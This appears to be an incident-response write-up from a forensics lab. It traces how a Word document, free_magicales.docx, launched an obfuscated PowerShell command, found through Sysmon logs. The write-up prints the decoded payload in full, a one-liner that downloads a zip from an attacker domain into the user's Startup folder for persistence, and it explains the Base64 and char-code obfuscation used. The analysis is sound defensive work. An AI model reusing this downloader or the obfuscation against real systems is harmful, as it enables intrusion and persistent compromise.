# Initial Access – Malicious Document Analysis

## 1. Overview

The first question is how the attacker got onto the workstation. The answer is in one Sysmon process creation event and the chain it started.

Evidence: `Evidence/02-Initial-Access/`, four screenshots.

## 2. The document

Filtering `sysmon.csv` in Timeline Explorer on `winword.exe` with `Event Id = 1` leaves a single row, `2022-06-20 17:...`, Map Description `Process creation`, User Name `TEMPEST\benimaru`.

The event's own fields:

| Field | Value |
| --- | --- |
| `UtcTime` | `2022-06-20 17:13:12.410` |
| `ProcessGuid` | `4bbef3ae-aaa8-62b0-2e0a-000000000700` |
| `ProcessId` | `496` |
| `Image` | `C:\Program Files (x86)\Microsoft Office\root\Office16\WINWORD.EXE` |
| `FileVersion` | `16.0.14026.20302` |
| `Company` | `Microsoft Corporation` |
| `OriginalFileName` | `WinWord.exe` |
| `CurrentDirectory` | `C:\Users\benimaru\Downloads\` |
| `User` | `TEMPEST\benimaru` |

The command line is where the document appears:

```text
"C:\Program Files (x86)\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\benimaru\Downloads\free_magicales.docx" /o "#####"
```

`free_magicales.docx`, in the user's Downloads folder, opened by Word at `17:13:12`. A `.docx` name is not evidence of anything by itself, and nothing in this repository shows the document's contents. What follows is what makes it the entry point.

One inconsistency worth recording rather than smoothing over: the grid's `Process Id` column shows `2800` for this row while the event data in the same row says `ProcessId 496`. The next step searches on `496`, and the search returns results, so `496` is the value that behaves as Word's process ID.

### Evidence

![Malicious document](../../Evidence/02-Initial-Access/Malicious-Document1.png.png)

![Word execution](../../Evidence/02-Initial-Access/Word-Execution2.png.png)

## 3. The child process

Searching the CSV for `ParentProcessID: 496, ParentProcessGUID: 4bbef3ae-aaa8-62b0-2e0a-000000000700` returns the process Word created.

Its command line is not readable at first glance, because it is built at runtime instead of being written out:

```text
...char]58+[char]58+[char]58+[UTF8.GetString([System.Convert]::'+[char]58+'FromBase64String('+[char]34+'JFwcD1...']34+')')))))|./../../../../../../../../../../../../../../Windows/System32/mpsigstub.exe"
```

Two things are happening in that string.

The command assembles itself from character codes: `[char]58` is a colon, and `[System.Convert]::FromBase64String(...)` decodes a blob that is spliced into the command line. A command line written this way defeats simple string matching, because the string that matters never appears in the log in readable form.

The tail is a path traversal ending at `Windows\System32\mpsigstub.exe`. `mpsigstub.exe` is a signed Microsoft binary, and it is used here to host the PowerShell command so that the parent of the payload is a trusted executable rather than something obvious.

### Evidence

![Child process creation](../../Evidence/02-Initial-Access/Sysmon-Process-Creation3.png.png)

## 4. Decoding the payload

The Base64 blob was decoded in CyberChef with the `From Base64` operation (`A-Za-z0-9+/=` alphabet, `Remove non-alphabet chars` checked). 318 bytes in, 238 bytes out:

```powershell
$app=[Environment]::GetFolderPath("ApplicationData");cd "$app\Microsoft\Windows\Start Menu\Programs\Startup"; iwr http://phishteam.xyz/02dcf07/update.zip -outfile update.zip; Expand-Archive .\update.zip -DestinationPath .; rm update.zip;
```

Read in order, the command:

1. Resolves the user's roaming `AppData` path.
2. Changes directory to `...\Microsoft\Windows\Start Menu\Programs\Startup`, the per-user Startup folder.
3. Downloads `http://phishteam.xyz/02dcf07/update.zip` into it.
4. Expands the archive in place.
5. Deletes the zip.

That single line does two jobs. Downloading into the Startup folder means whatever the archive contains runs at every logon, which is persistence. Downloading at all means the document is only the first stage.

### Evidence

![CyberChef Base64 decode](../../Evidence/02-Initial-Access/Sysmon-Process-Creation4.png.png)

## 5. What is proven and what is inferred

Proven by the evidence:

* `free_magicales.docx` was opened by `WINWORD.EXE` under `TEMPEST\benimaru` at `2022-06-20 17:13:12.410`.
* Word created a child process whose command line decodes to the PowerShell above.
* That PowerShell downloads a zip from `phishteam.xyz` into the Startup folder.

Inferred, and not shown by anything in this repository:

* How the document caused the child process. A macro is the usual mechanism for Word, but no VBA was extracted here, so the exact trigger is not documented.
* What the zip contained. The next stage picks up the archive being written and what came out of it.

The two entries in Sysmon event ID 2 (file creation time changed) in the preparation counts are a reminder that timestamps on this host may have been altered, so the `2022-06-20` times are used as recorded rather than assumed pristine.

## 6. Next stage

The download lands on disk and executes. That is documented in `03-Stage-2-Execution/analysis.md`, where the file creation event names the archive in the Startup folder and the next download uses `certutil`.
